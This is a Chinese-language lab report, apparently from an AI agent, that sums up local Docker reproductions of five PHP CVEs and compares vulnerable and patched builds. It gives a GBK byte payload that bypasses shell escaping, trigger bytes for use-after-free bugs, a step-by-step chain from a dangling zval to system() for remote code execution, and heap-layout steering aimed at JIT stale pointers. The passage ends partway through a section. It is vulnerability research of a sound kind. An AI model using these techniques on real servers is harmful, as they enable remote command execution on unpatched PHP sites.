# PHP CVE 复现汇总（2026-12-21 刷新）

本文件是**实际执行结果的汇总**。

- 2026-12-18：4 个 CVE 的 `REPORT.md` 均已刷新为实测结果
  （原草稿由无法访问 Docker 的子 agent 撰写，已取代）；CVE-2026-151070 的实验台与实测结果
  为本工作区 12/18 既有内容（12-20 迁移进来），**我未重新执行**。
- 2026-12-20：`cve-2026-150630` 与 `cve-2026-151113` 的实验台整体重写并刷新到本目录。
  **150630 已做到任意命令执行**；151113 仍停在内存破坏。
  上一版的实验台与全部实测证据保留在各自的 `previous-stage/`。
- 2026-12-21：`cve-2026-150691` 新增 `rce/` 实验台 —— 12-18 那版**结构上不可能触发**
  （payload 无函数调用），新版换成调用图后**内存破坏确定性复现 4/4 + 修复版 A/B 确认**，
  并把九个陈旧指针全部压到客户端可控字节上（9/9）、做出确定性静默错误编译。
  **RCE 未达。** 12-18 版实验台与证据原样保留。

## 范围与方法

- 目标：5 个 PHP 官方 2026-12-17 发布的 CVE，CVSS 4.0 = 9.2 ~ 9.3
  （4 个由我测试；CVE-2026-151070 的实验台与实测结果为本工作区 12/18 既有，我未重跑）
- 镜像：官方 `php:8.2.36-apache`（受影响）vs `php:8.2.37-apache`（已修复）
- 全部在本地隔离 Docker 内，端口仅绑 `127.0.0.1`
- 验证用无害标记（容器内 `touch /tmp/...`、`id > /tmp/pwned.txt`）
- **未使用任何第三方 exploit 仓库**；150630 的 RCE 利用链完全基于 php-src 源码与官方镜像自行推导
- 修复版本：8.2.37 / 8.3.38 / 8.4.29 / 8.5.14 / 8.6.1

## 结论总表

| CVE | 组件 | 结论 | 8.2.36 | 8.2.37 |
|---|---|---|---|---|
| CVE-2026-128988 | ext-standard | **已复现 + A/B** | 标记文件被创建 | 未创建 |
| CVE-2026-151113 | sapi-apache2handler | **已复现 + A/B**（内存破坏，**未达 RCE**） | 嵌套请求插在外层脚本中间 + `zend_mm_panic` | 交错顺序反转 / 无崩溃 |
| CVE-2026-150630 | sapi-apache2handler | **已复现 + A/B + RCE** | `id > /tmp/pwned.txt` 落地（`uid=33(www-data)`） | 标记文件未创建 |
| CVE-2026-150691 | ext-opcache | **已复现内存破坏 + A/B**（12-21 新实验台；**未达 RCE**） | 4/4 `AH00052 … Segmentation fault (11)` | 0/4 崩溃，校验和正确 |
| CVE-2026-151070 | ext-mysqlnd | **已有实验台 + 实测 A/B**（12/18 构建，我未重跑） | 3 行（注入） | 0 行（安全） |

---

## CVE-2026-128988 — legacy 字符集 shell 转义绕过 → 命令注入

**已复现：`escapeshellcmd()`（37 次注入）与 `mail()` 第 5 参数（37 次注入）。**
**`escapeshellarg()` 未复现**（1598 用例零注入）。

- 前提：`setlocale(LC_CTYPE,'zh_CN.GBK')`，子 shell 继承 `LC_CTYPE="POSIX"`（PHP 与 shell 用不同字符集解码）
- Payload（25 字节）：`\x81` + `|touch /tmp/pwn_cmd_pipe`
  - GBK trail byte 范围含 ASCII `0x40–0x7E`，`|`(0x7C) 是合法 trail byte
  - PHP 把 `\x81|` 当作**一个多字节字符**整体复制、不转义；POSIX locale 的 bash 看到裸管道符

| | 8.2.36 | 8.2.37 |
|---|---|---|
| `escapeshellcmd` 输出 | `echo <81>\|touch …` | `echo <81>''\|touch …` |
| 管道符 | **未转义** | 已转义 + 插入空引号串 |
| 标记文件 | **已创建** | 未创建 |
| 对照组（无 lead byte） | 未创建 | 未创建 |

8.2.37 插入的 `''` 正是修复提交 7c60ed3 描述的做法：「put an empty quoted string between a high-bit byte and the escaping backslash」。

### 全量扫描（`setup.sh` / `probe.php` / `run-ab.ps1`，6592 用例 × 2 镜像）

| | 8.2.36 | 8.2.37 |
|---|---|---|
| 总用例 | 6592 | 6592 |
| **注入成功** | **96** | **0** |
| 45 个分组判定 | 2 组 `BYPASS-REPRODUCED` | **全部 `no-bypass`** |

按函数（8.2.36）：

| 函数 | 注入次数 | 结论 |
|---|---|---|
| `escapeshellcmd()` | **37** | ✅ 绕过 |
| `mail()` 第 5 参数 | **37** | ✅ 绕过 |
| `escapeshellarg()` | **0**（1598 用例） | ❌ **未复现** |

**关键发现**：绕过**只在 PHP 与 shell 使用不同字符集时成立**——
`shellC` 10 次、`cross:X→Y` 共 64 次，而 **`same`（同一字符集）448 个用例零注入**。
与修复提交原文一致：「PHP and the shell may decode a command with **different** charsets」。

修复版判据：`php_pairs` 表中 8.2.36 为 `|=PAIR`（整体复制不转义），8.2.37 为 `|=ESC`。

**`escapeshellarg()` 在 1598 个用例中一次都没绕过**——公告点名了它，但本扫描未找到可用触发
（含 GB18030 的「高位字节 + 数字」四字节序列）。这是实在的阴性结果，不排除存在未覆盖的形状。

### 最小复现已落盘

`minimal-setup.sh` / `minimal-probe.php` / `minimal-ab.ps1` —— 已验证可运行，
复现结果与上表一致（8.2.36 注入、8.2.37 未注入、对照组两版均未注入）。

---

## CVE-2026-151113 — apache2handler 内部重定向 UAF

**已复现。** 证据：`cve-2026-151113/evidence/ab-run.txt`（12-18 版 `out/run.log` 已按简化要求删除）

触发字节取自官方在修复版新增的回归测试 `sapi/apache2handler/tests/ghsa-6mvj-rw88-vq2q-*.phpt`（非猜测）。
最小形式 225 字节：chunked multipart，chunk 1 合法（size `40` = dechex(64)），chunk 2 的 size 行是非十六进制词 `invalid`。

| 指标 | 8.2.36 | 8.2.37 |
|---|---|---|
| 崩溃指示行 | **19** | 0 |
| `status=NO RESPONSE` | **12** | 0 |
| `error-ran-400/500` 标记 | 有 | 无 |

关键日志（8.2.36）：
```
AH00051: child pid 17 exit signal Segmentation fault
AH00051: child pid 46 exit signal Segmentation fault (11), possible coredump in /var/coredumps
AH00051: child pid 69 exit signal Abort (6), possible coredump in /var/coredumps
zend_mm_heap corrupted
```

行为学判据（不依赖崩溃）：`body-script-input` 的 PHP trace 显示外层请求在嵌套 ErrorDocument 请求之后继续执行——
```
S input.php before-read uri=/input.php t=... pid=93
E error.php status=400  uri=/input.php t=... pid=93
S input.php after-read  uri=/input.php t=... pid=93
```
官方修复版测试断言 `S input.php after-read` 不应出现。

**修复提交** 4d95c49「defer Apache ErrorDocument reentry」：绝不在活动请求内启动新 PHP 请求。

### 2026-12-20 刷新：换了判据，并用 gdb 定位到破坏点

上一版靠「崩溃行数 / NO RESPONSE」判断；这一版改用**不依赖崩溃**的交错顺序判据
（`www/trigger.php` 与 `www/error.php` 都往 `/tmp/order.log` 追加）：

| | `/tmp/order.log` |
|---|---|
| 8.2.36 | `outer-pre` / `error.php-ran` / `outer-post` ← 嵌套 PHP 请求插在外层脚本中间 |
| 8.2.37 | `outer-pre` / `outer-post` / `error.php-ran` ← 被推迟到请求关闭之后 |

gdb 附加 worker 得到的崩溃栈（8.2.36）：

```
#0  zend_mm_panic
#1  _efree.cold
#2  zend_array_destroy        ht = 0x7d6fb2603188
#3  destroy_op_array
#4  zend_execute_scripts
#5  php_execute_script
#6  php_handler
```

即外层请求的 `op_array` 在收尾时，其中一个 `zend_array`（`static_variables`）
**已经不是合法堆块** —— 嵌套请求的 shutdown 把它释放了。这是货真价实的 UAF / 非法释放。

同时外层还丢了 `SG(server_context)`（NULL，之后任何 `echo` 解引用 NULL）、
`EG(objects_store).object_buckets`（NULL，之后 `new Foo` 直接写 NULL），
`EG(symbol_table)` / `EG(vm_stack)` / `EG(regular_list)` 全被嵌套请求的实例替换。

**仍未达到 RCE**。完整的根因、能力矩阵、已排除路线与前提条件分析见
`cve-2026-151113/README.md` 的 **RCE Test Analysis** 章节，要点：

- 破坏的根因是嵌套请求 `zend_activate()` 的 `memset(CG(map_ptr_real_base), 0, ...)`
  把整个 map_ptr 表清零；外层 `op_array` 的 run_time_cache 走 map_ptr 间接寻址，
  收尾时 `destroy_op_array()` 的 `efree(ZEND_MAP_PTR(...))` 释放的是嵌套请求填进去的指针。
- **外层请求的数据是「泄漏」不是「释放」**：`init_executor()` 覆盖 `EG(vm_stack)` /
  `EG(symbol_table)` / `EG(objects_store)` 却不释放旧值，嵌套请求释放的都是它自己的状态。
- 已实测排除三条路：**late-body 变体根本不产生破坏**（`echo`/`new` 都正常）；
  **opcache + 共享 op_array 不产生执行期 UAF**（`persistent_functions_count` 保护了外层条目）；
  **能真正制造执行期 UAF 的 `full_tables_cleanup` 分支是死代码**（全仓库只有 `= 0`，无人设 1）。
- 剩下的两个硬缺口：执行期没有可定向的写/释放原语；没有地址泄露。

这是「一次性全局 executor 拆毁」，与 150630 的「可定向悬垂 zval」性质不同。

---

## CVE-2026-150630 — apache2handler include 中止后内存破坏

**已复现。** 逐模式证据见 `cve-2026-150630/REPORT.md`（§7–§8）；
RCE 证明见 `cve-2026-150630/evidence/ab-run.txt`（原始 `out/` 与 `out-console.log` 已按简化要求删除）

| 模式 | 作用域 | 8.2.36 恢复 | 8.2.37 恢复 | 8.2.36 worker 死亡 |
|---|---|---|---|---|
| vars | in-scope | **1/1** | 0/1 | – |
| ssi | in-scope | **1/1** | 0/1 | – |
| fatal | in-scope | **5/5** | 0/5 | ✅ |
| fatal_vars | in-scope | **5/5** | 0/5 | ✅ |
| timeout | in-scope | **5/5** | 2/5 | ✅ |
| deep / deep_nested | in-scope | 0/1 | 0/1 | ✅（崩溃即信号） |
| timeout_sleep | in-scope | 2/2 | 2/2 | – |
| disconnect | in-scope | 0/5 | 0/5 | – |
| 7 个负对照 | control | 1/1 | 1/1 | – |

核心 A/B（官方测试形状 `official_vars.php`）：
```
8.2.36: before / after:42 / shutdown     ← 外层脚本恢复执行
8.2.37: before / shutdown                ← 与 php-src 修复版断言一致
```

**破坏读数**：`OUTER-POST vars after:123` —— 一个 `Box` 的 `->data` 两条语句前刚赋值为 42，读回 **123**。
8.2.36 上 24 次，8.2.37 上 **0 次**（8.2.37 的 17 次读数全部正确）。

**修复提交** cebb1f9「stop Apache request after include bailout」：只有真正的 bailout 才触发；
`exit` / `throw` / 超内存限制时请求仍合法继续（这 7 个负对照在两个镜像上都恢复执行，证明实验台可靠）。

### 三条保留意见

1. `timeout` 在修复版恢复了 2/5 —— 那两次打印了 `inner-timeout-after`，被包含脚本的 30s 循环在定时器触发前就退出了，
   include 根本没 bailout。是竞态，不是修复绕过。
2. `timeout_sleep` 两个镜像都恢复 2/2 —— `max_execution_time` 用 `ITIMER_PROF`（CPU 时间），`sleep()` 不触发 bailout。
   **该变体不是真正的 bailout**，不是实验台失败。
3. `disconnect` 受影响版确认恢复执行（`INNER-DISCONNECT-BEGIN` → 341ms 后 `OUTER-AFTER-VIRTUAL rc=true` + `inner_leak=no`），
   但**修复版一侧我未能独立隔离验证**（该模式下 `LAB_ECHO=false`，恢复标记进不了响应体）。按「证据较弱」记录。

### 破坏原语量化（`www/quant.php`）

测量原语的**属性**——这正是决定「能否 RCE」的三项判据。7 组（pad 长度 24/64/256/4096 × off 0/16 × val 65/123/255）：

| 判据 | 结果 |
|---|---|
| 可控性（读回值是否跟随攻击者输入） | ❌ 7/7 全部读回正确的 `42` |
| 跨对象性（相邻对象是否被污染） | ❌ `REACH corrupted=none of 8`，0 次 |
| 可写性（写一个 zval 是否落到另一个） | ❌ `BACKWRITE changed=no`，0 次 |

但同一探针换 `/child_fatal.php`（被包含脚本 `deep(20000, true)`，VM 栈上 2 万帧）时 **worker 直接崩溃**。

### 真实应用形态实验台（`www/app.php` + `www/inc/`）

session + 请求解析 + view model + 模板 + 小对象图，包住 `virtual()` 子请求，每配置 10 次：

| | 8.2.36 | 8.2.37 |
|---|---|---|
| `page=ok`（无 bailout，对照） | resumed **10/10** | resumed **10/10** |
| `page=report`（20000 层深栈 bailout） | resumed **30/30** | **bailed 30/30** |
| `ctrlBad` / `reachBad` / `backWrite` | **0 / 60** | 0 |
| worker 崩溃 | **0 / 60** | 0 |

**两个结论**：
1. **漏洞本身在真实应用代码里确定性可复现**（30/30 vs 0/30）。
2. **内存破坏在真实应用代码里一次都没出现**（0/60），包括那个在合成探针里直接崩 worker 的 20000 层深栈形状。

即：破坏的**发生与落点**取决于外层脚本自身的分配序列——在手工调过的 `outer.php` 里 24/34 触发，
在真实应用形态的代码里 0/60。攻击者控制的是请求（body / header / 时机），不是外层脚本的代码。

### 2026-12-20 刷新：**已做到任意命令执行**

上一版把「可控性 / 跨对象性 / 可写性」三项判据都判成 ❌（7 组 + 60 次全阴性）。
这一版换了一个**更精确的原语**，三项全部成立：

**根因细化** —— `zend_bailout()` 只做 `EG(current_execute_data) = NULL; LONGJMP(...)`，
`zend_detach_symbol_table()` 与 `zend_vm_stack_free_call_frame()` 都不执行；
而 `ZEND_DO_ICALL` 在 `virtual()` 返回后会把 `EG(vm_stack_top)` 复位到调用帧基址，
子请求顶层帧正是从那里分配的。于是：

> `EG(symbol_table)` 里被包含脚本的 CV 名 == 外层脚本**下一次调用的第 N+7 个参数槽**。
> `i_free_compiled_variables()` 释放参数但不清槽 ⇒ 该全局变量成为**悬垂 zval**。

（`www/prim1.php` 演示别名，`www/prim7.php` 校准 size class：`new B1`（56 字节）
抢回 `str_repeat('A',23)` 的块。）

**利用链**（`www/rce.php`，3 轮 `sink12()`，偏移取自 `php:8.2.36-apache`）：

| 轮 | 动作 | 得到 |
|---|---|---|
| 1 | 悬垂 IS_STRING 覆盖真实 `zend_object` | `std_object_handlers` → libphp 基址 |
| 1 | 伪造 `IS_STRING` zval 写进 `properties_table[0]` → 任意读 | `.got.plt[__errno_location]` → libc 基址 → `system` |
| 2 | 堆字符串里放伪造 `zend_object_handlers`（`read_property` @ +32） | 该字符串地址 |
| 3 | 堆字符串里放伪造 `zend_object`（首字节即 shell 命令，+24 处为 handlers） | `$o->a->x` == `system("id > /tmp/pwned.txt")` |

注意：必须**直接通过 `$GLOBALS['g0'][i]`** 读写；一旦取副本 refcount 变 2，
后续字符串偏移写入会 *separate* 而不是原地写。

**实测**（`evidence/ab-run.txt`）：

| | 8.2.36 | 8.2.37 |
|---|---|---|
| `/tmp/pwned.txt` | `uid=33(www-data) gid=33(www-data) groups=33(www-data)` | **未创建** |

命令长度上限 23 字节（`handlers` 指针必须落在对象偏移 24 之后）；
`system` 的返回值会被 VM 当 `zval*` 解引用，命令执行完之后进程崩溃 —— 预期行为。

**前置条件**：目标跑 mod_php，且应用里存在 `virtual()` 或 SSI include；
攻击者需要能让被包含脚本 bail out（致命错误 / 超时 / 连接断开），不需要自己上传脚本。

---

## CVE-2026-150691 — opcache JIT 编译期间进程终止后内存破坏

**已复现内存破坏 + A/B（12-21 新实验台）。RCE 未达。** 旧实验台（12-18）的 4 个 `evidence-*` 目录保留在原处。

### 2026-12-21 复查：为什么 12-18 的实验台**结构上就不可能触发**

对照修复提交 `022e9c4` 与 8.2.36 源码，两个 payload 都无法留下陈旧结构：

| Payload | 模式 | 为什么不可能触发 |
|---|---|---|
| `big.php` —— 6 个 40 000 条**直线整数语句、无函数调用**的函数 | `opcache.jit=function` | `zend_jit_collect_calls()` → `zend_analyze_calls()` 找不到调用，`caller_info` / `callee_info` 保持 NULL；唯一会陈旧的 `call_map` 在被读取前就被 `zend_real_jit_func()` 覆写 |
| `hot.php` —— 6 个嵌套循环函数、**无函数调用** | `opcache.jit=tracing` | trace 从不跨调用，`op_arrays[]` 只有 trace root，而 root 每次都由 `zend_jit_trace_build_ssa()` **先重置再重建**；`zend_jit_trace.c:1281` 的 `if (ssa->cfg.blocks_count) { /* pass */ }` 复用分支永远拿不到陈旧结构 |

所以 `reproduced=no` 是对那个实验台的**正确观测**，但它说明不了漏洞本身。

**新建了 `cve-2026-150691/rce/`**（带调用图的 payload：`cve_leaf` / `cve_mid` / `cve_top`）。
关键配置：`LAB_JIT=tracing LAB_N=200 LAB_MID=40000 LAB_LEAF=8`、`MaxRequestWorkers 1`、`n=80`。

#### 复现（4/4 崩溃）

- **窗口在「脚本加载/持久化」阶段，不在首次调用。** `opcache.jit=tracing` 下每个函数的共享
  `zend_func_info` 是在 **persist 时**的调用图分析里填的（`zend_jit_script` → `zend_build_ssa`）。
  加载阶段实测 **0.159 s**。所以 `run.php` 的标记必须打在 `require` **之前** —— 打在 require 之后
  永远打不中窗口；kill 早于 0.16 s 则脚本还没持久化，替代 worker 直接重新持久化，什么都不陈旧。
- **gdb 自包含读取**（`gdb-live.txt`，在同一进程内学地址）：

  ```
  replacement: <main>=0 cve_top=1 cve_mid=0
      >>> at cve_top: cve_mid was NOT rebuilt before this point (reuse branch)
    BUILD_SSA op_array=0x7bc745995140 cve_leaf
    Program received signal SIGSEGV, Segmentation fault.
    0x00007bc773b5ba7e in ?? () from .../opcache.so
  ```

  `<main>=0` = 脚本没有重新持久化（复用被杀 worker 留下的 `op_array` 与 `func_info`）；
  `cve_mid=0` = `zend_jit_trace_build_tssa()` 走了 `/* pass */` 复用分支；随后走陈旧 SSA → SIGSEGV。
- **不挂 gdb 的 A/B**（`evidence/repro-1221.txt`）：

  | delay | 8.2.36 | 8.2.37 |
  |---|---|---|
  | 0.180 | `AH00052: child pid 7949 exit signal Segmentation fault (11)` | 无崩溃，`sum=123194593` |
  | 0.220 | `AH00052: child pid 8001 exit signal Segmentation fault (11)` | 无崩溃，`sum=123194593` |
  | 0.260 | `AH00052: child pid 8053 exit signal Segmentation fault (11)` | 无崩溃，`sum=123194593` |
  | 0.300 | `AH00052: child pid 8105 exit signal Segmentation fault (11)` | 无崩溃，`sum=123194593` |

#### 一次必须撤回的误报

早期探针把上一轮学到的 `func_info` 地址固定到下一轮读。**这是无效的**：`opcache_reset()` 会改变
共享内存布局，自校验打印 `[learn] real_fi=0x7bc773874180 pinned_fi=0x7bc773883180 MATCH=0`。
在错误地址上读到的「垃圾」（`blocks_count=1938255416`、以及 `0x8ca000008ca` / `0x4e5000004e5`
的指针模式）**必须作废**。上面所有结论都来自同进程学地址的 `gdb-live.txt`。

#### 朝 RCE 走的落点测量

`gdb-crash.txt`（`catch signal SIGSEGV` + `info proc mappings`）测出陈旧指针的实际落点，
完整数据见 `evidence/layout-1221.txt`：

| | ASLR 开 | ASLR 关（`LAB_NO_ASLR=1`） |
|---|---|---|
| `pc` | `0x7bc773adba80`（opcache.so） | `0x7ffff4eea282`（opcache.so） |
| `si_addr` | `0x7bc742c00180` | `0x7fffc3600048` |
| OPcache SHM | `0x7bc743800000 – 0x7bc773800000` | `0x7fffc4c00000 – 0x7ffff4c00000` |
| zend 堆 | `0x7bc773800000 – 0x7bc773a00000` | `0x7ffff4c00000 – 0x7ffff4e00000` |
| 低于 SHM 起点 | **12.5 MB** | **22 MB** |

两种情况下 `si_addr` 都**未映射**（`x/32gx si_addr-128` 报 "Cannot access memory"）。
**blob 覆盖不到那个地址**：blob 在 `[anon:zend_alloc]`，比陈旧指针的目标地址**高约 48 MB**，
所以 blob 只能改变布局，不能把可控字节放到那里。

blob 大小扫描（`blob-sweep.ps1`，`KillDelay=0.220`，`n=80`）：无 blob / 50 000 / 200 000 /
400 000 / 800 000 / 1 200 000 / 2 000 000 / 3 200 000 全部段错误；只有 1 000 000 在 ASLR 开时
**存活过一次**且校验和正确（`sum=123194593`），不可复现。**没有任何一档产生错误结果。**

#### 布局普查（死进程侧）

`gdb-survey.txt` 在**被杀 worker** 上、等 `cve_mid` 的 SSA 建好后的第一个 `cve_top` 构建点，
导出共享 `zend_func_info`（完整数据见 `evidence/survey-1221.txt`）：

```
cve_mid func_info = 0x7bc7738b5180        (在 OPcache SHM 里)
  cfg.blocks_count = 15002  cfg.edges_count = 20000
  cfg.blocks       = 0x7bc743001018
  cfg.predecessors = 0x7bc7430eb698
  cfg.map          = 0x7bc7432061f8
  ssa.vars_count   = 0       ssa.blocks/ops/vars/var_info = (nil)
  caller_info      = 0x7bc7738b55e0  callee_info = 0x7bc7738b5520   (都在 SHM 里)
  call_map         = 0x7bc743401018
```

**所有陈旧指针都落在同一个 8 MB 的 `[anon:zend_alloc]` chunk 里（`0x7bc743000000`）**，
它紧贴在 OPcache 共享段下方 —— 那就是 trace 编译用的编译器 arena（`CG(arena)`）。
`cfg.blocks` 周围是真实的 CFG 数据（`0x7bc74300104c`、`0x80000001`、`0x000000020000001b`、
`0xffffffffffffffff` …），不是模式。

替代进程在同样地址映射了同一个 SHM，但**没有**那个 chunk，所以 `si_addr` 未映射。

**光分配同样大小不够** —— 替代进程里 8 MB blob 产生的 chunk 比死进程**低 2 MB**，
陈旧指针的目标地址也随之移动（`0x7bc742c00180` → `0x7bc742200180`），blob 始终盖不住：

| | arena / blob chunk | 顶 |
|---|---|---|
| 死进程，200 KB blob | `0x7bc743000000 – 0x7bc743800000`（8 MB） | 紧贴 SHM |
| 替代进程，8 MB blob | `0x7bc742e00000 – 0x7bc743601000`（8 MB + 4 KB） | 低于 SHM 2 MB |

差的是**死进程与替代进程之间的布局差**，不是大小不匹配：替代进程在 SHM 下方多映射了约 2 MB。

**要补上它**：(1) 在同一轮、同一请求下同时测出死进程 arena chunk 地址与替代进程 blob chunk 地址；
(2) 算出差值（本例 ≈ 2 MB），在替代进程里加一块该大小的**填充分配**，把 blob chunk 顶到死进程的地址；
(3) 此时陈旧的 `cfg.blocks` / `cfg.predecessors` / `cfg.map` 读到的就是 blob 的字节，即
**攻击者可控的 `zend_cfg` / `zend_ssa` 内容** —— 正是通告说的「JIT takes the types of values
from the data it finds there」那一步。

#### 布局普查成功：陈旧指针已落在攻击者可控字节上

`cover2.ps1` 在同一轮内测两侧，并读出替代进程里每个陈旧指针处的内存。
**给死进程与替代进程不同的 blob 大小**（200 KB vs 8 MB），替代进程的 blob chunk 就盖住了
死进程编译器 arena 所在的地址段：

```
0x00007bc742800000 0x00007bc743601000 0xe01000  rw-p [anon:zend_alloc]   <- 覆盖 0x7bc743001018 .. 0x7bc743401018
0x00007bc743800000 0x00007bc763800000 0x20000000 rw-s /dev/zero (deleted) <- OPcache SHM
```

六个陈旧指针全部落在已映射的 `zend_alloc` 区（6/6），其中**四个读到的是客户端 blob 的字节**：

```
--- cfg.blocks @ 0x7bc743001018 ---       0x4141414141414141 x8
--- cfg.predecessors @ 0x7bc7430eb698 --- 0x4141414141414141 x8
--- cfg.map @ 0x7bc7432061f8 ---          0x4141414141414141 x8
--- call_map @ 0x7bc743401018 ---         0x4141414141414141 x8

--- caller_info @ 0x7bc7738b55e0 ---      0x00000000000f422b  0x000000003b9aca07 ...   (1000043, 1000000007)
--- callee_info @ 0x7bc7738b5520 ---      0x00000000000f4243  0x0000000000000005 ...   (1000003)
```

替代进程**存活并返回了正确校验和**（`sum=123194593`，`blob_len=8388608`，
`blob_md5=518886cb…`）。也就是说：**陈旧 SSA 现在是在攻击者可控内存上被遍历而不崩溃** ——
通告说的「stale pointers meet data of the current process instead of unmapped memory」
这一情形，从碰运气变成了可复现。

> ⚠️ **更正（12-21 晚）**：上面这一节的结论**必须作废**。一次请求里有**两个** `cve_mid`
> op_array —— `0x7bc773809408`（脚本加载期调用图分析用的 pre-persist 版）与
> `0x7bc745995dc8`（持久化进 OPcache SHM 的版本）。trace 通过
> `ZEND_FUNC_INFO(op_array)` 复用的是**持久化那个**，即 `func_info = 0x7bc745f3c840`；
> 而 `gdb-survey.txt` 从**第一次** `cve_mid` 构建学地址，学到的是脚本加载期的
> `0x7bc7738b5180`。所以「15002 blocks」「四个指针读到 blob 字节」都是**读错了对象**。
> **不受影响**：`repro-1221.txt` 的崩溃复现来自持久化对象，仍然成立；
> `gdb-live.txt` 的「cve_mid 未被重建」也是针对 trace 阶段说的，同样成立。
> 详见 `evidence/survey2-1221.txt`。

#### post-inference 普查（正确对象）

`gdb-survey2.txt` 改为从**最后一次** `cve_mid` 构建学地址，并把 kill 点挪到
`cve_mid` 的 `zend_ssa_inference()` 之后（`zend_jit_trace_build_ssa` 的顺序是
`analyze1 → zend_build_ssa` → `zend_analyze_calls` → `analyze2 → zend_ssa_inference`）。
victim pid 9800，`cve_mid func_info = 0x7bc745f3c840`：

```
  cfg.blocks_count = 15011    cfg.edges_count = 20009
  cfg.blocks       = 0x7bc743601018
  cfg.predecessors = 0x7bc7436ec018
  cfg.map          = 0x7bc743500fa0
  ssa.vars_count   = 180054   ssa.sccs = 180049
  ssa.blocks       = 0x7bc7436ff8c0
  ssa.ops          = 0x7bc742c00018
  ssa.vars         = 0x7bc742200018
  ssa.var_info     = 0x7bc740c00018      <- 只有在这个 kill 点才被填充
  caller_info      = (nil)
  callee_info      = 0x7bc7416001d8
  call_map         = 0x7bc741600218
```

**`ssa.var_info` 现在有值了** —— 正是通告说 JIT 从中取类型的那个字段。

#### 中间 kill 点（持久化对象 + inference 之前）与一个实测阻塞点

`gdb-survey3.txt` 把两个变量解耦：在 `zend_ssa_inference()` **入口**、且 op_array 是
`cve_mid` 时杀 —— 对象是持久化那个，但 `ssa.var_info` 仍为 nil。victim pid 10474：

```
cve_mid func_info = 0x7bc745f3c840  (op_array=0x7bc745995dc8)
  cfg.blocks_count = 15011    cfg.edges_count = 20009
  cfg.blocks       = 0x7bc743601018
  cfg.predecessors = 0x7bc7436ec018
  cfg.map          = 0x7bc743500fa0
  ssa.vars_count   = 180054   ssa.sccs = 180049
  ssa.blocks       = 0x7bc7436ff8c0
  ssa.ops          = 0x7bc742c00018
  ssa.vars         = 0x7bc742200018
  ssa.var_info     = (nil)
  caller_info      = (nil)
  callee_info      = 0x7bc7416001d8
  call_map         = 0x7bc741600218
```

死进程的 arena chunk `0x7bc743400000 – 0x7bc743800000`（4 MB）**紧贴 OPcache SHM**。
替代进程的大块分配够不到那里 —— 实测（每次一块 blob）：

| blob | chunk | 顶 |
|---|---|---|
| 4 MB | `0x7bc742c00000 – 0x7bc743601000` | `0x7bc743601000` |
| 8 MB | `0x7bc742800000 – 0x7bc743601000` | `0x7bc743601000` |
| 16 MB | `0x7bc742000000 – 0x7bc743601000` | `0x7bc743601000` |
| 32 MB | `0x7bc740e00000 – 0x7bc743601000` | `0x7bc743601000` |

**只有底在动。顶永远钉在 `0x7bc743601000`**，比 SHM 低 2 MB，而
`0x7bc743601000 – 0x7bc743800000` 这 2 MB 空隙**永远填不上** —— 第二块分配落在第一块**下方**，
不是落进空隙（`blob=32MB blob2=1/1.5/2MB` 与 `blob=16MB blob2=2MB` 四组都验证过）。

于是 32 MB blob 下 8 个指针覆盖 5 个，**而没覆盖的三个恰好是 JIT 最先走的那几个**：

| 陈旧指针 | 地址 | 是否覆盖 |
|---|---|---|
| `cfg.blocks` | `0x7bc743601018` | **否** —— 高出 chunk 顶 18 字节 |
| `cfg.predecessors` | `0x7bc7436ec018` | **否** |
| `ssa.blocks` | `0x7bc7436ff8c0` | **否** |
| `cfg.map` / `ssa.ops` / `ssa.vars` / `callee_info` / `call_map` | | 是 |

替代进程仍然在第一个上崩：`Cannot access memory at address 0x7bc743601018`。

**还差两点**：
- **覆盖 CFG 指针**：死进程 arena 紧贴 SHM，而替代进程的 PHP 级大块分配被钉在低 2 MB 处。
  没试过的路子：换分配形状（很多小字符串而不是一块大的）、改 `opcache.memory_consumption`
  让 SHM 移动、或让死进程先有一块更大的分配把 `CG(arena)` 压到 `0x7bc743601000` 以下。
- blob 必须**结构化**：`zend_ssa_var_info` 是
  `{ uint32_t type; zend_ssa_range range; zend_class_entry *ce; ... }`，均匀 `0x41` 意味着
  每个 SSA 变量 `type = 0x41414141`，不是有意义的 `MAY_BE_*` 掩码。

#### 确定性静默错误编译（12-21 晚）

均匀 `0x41` 的 blob 仍然崩（当成 `zend_basic_block` 读，每个字段都是 `0x41…`，遍历立刻跟上假的
`successors`）。**零填充**的 blob 让所有指针为 nil、所有计数为 0，遍历活下来 —— 而它读到的分析数据
就是错的。

配置：kill 点 `gdb-survey2.txt`（post-inference），**死进程 blob 4 MB `A`、替代进程 blob 48 MB `0x00`**，
`run.php?f=top&n=80`。九个陈旧指针（含 `ssa.var_info`）全部落在替代进程 blob 内，零读取错误。

**8.2.36 —— 3/3，确定性：**

```
Warning: Undefined variable $a in /var/www/html/target.php on line 29   (x12)
f=top n=80 pad=0 sum=358019122 elapsed=0.253 blob_len=50331648 blob_md5=f6a7b2f7…
```

期望 `sum=123194593`。**不崩溃、错误日志里没有任何 fault。**

**8.2.37 —— 完全相同配置，正确：**

```
f=top n=80 pad=0 sum=123194593 elapsed=0.251 blob_len=50331648 blob_md5=f6a7b2f7…
```

`target.php` 第 29 行是 `cve_mid` 里的 `$a = ($a * 3 + $b) % 1000003;` —— JIT 生成的代码把 `$a`
当成未定义变量，因为它生成代码所依据的类型/别名信息来自 blob。这正是通告原文：
「The JIT takes the types of values from the data it finds there and generates machine code that
relies on them. With wrong type information that code treats a value as a different type than it has.」

**本实验台已端到端打通的链条**：

1. worker 在编译中途被杀，共享内存里留下已填充的 `zend_func_info`（`repro-1221.txt`）
2. 替代 worker 复用而不重建 —— `cve_mid` 从未被重建（`gdb-live.txt`）
3. 九个陈旧指针（含 `ssa.var_info`）全部被指向客户端可控字节（`cover8-1221.txt` / `survey3-1221.txt`）
4. JIT 用这份数据生成代码，程序静默算出错误答案 —— 8.2.36 上 3/3，8.2.37 上 0/3

**还没到的**：任意读写与控制流劫持（目前是错误编译，不是生成代码里的内存安全原语）；blob 是均匀零，
`zend_ssa_var_info.type = 0` 表示「无类型信息」，这才是 `Undefined variable` 行为的来源 ——
换成刻意挑选的 `MAY_BE_*` 掩码才是往「有内存安全后果的类型混淆」走的下一步。

#### 攻击者可控的类型掩码改变 JIT 代码生成（12-21 晚；**结论已被后两轮推翻**）

`www/mkblob.php` 生成 48 MB blob：除 `ssa.var_info`（blob 偏移 `0x200000`，180054 项 × 48 字节，
数组 `0x200000 .. 0xa3e020`）外全零。blob 数据起点 `0x7bc740600018`（`zend_string` 头在
`0x7bc740600000`，`len=0x3000000` 在 `+0x10`，`val` 在 `+0x18`）。九个陈旧指针的 blob 偏移：

```
ssa.var_info 0x200000   callee_info 0xC001C0   call_map 0xC00200
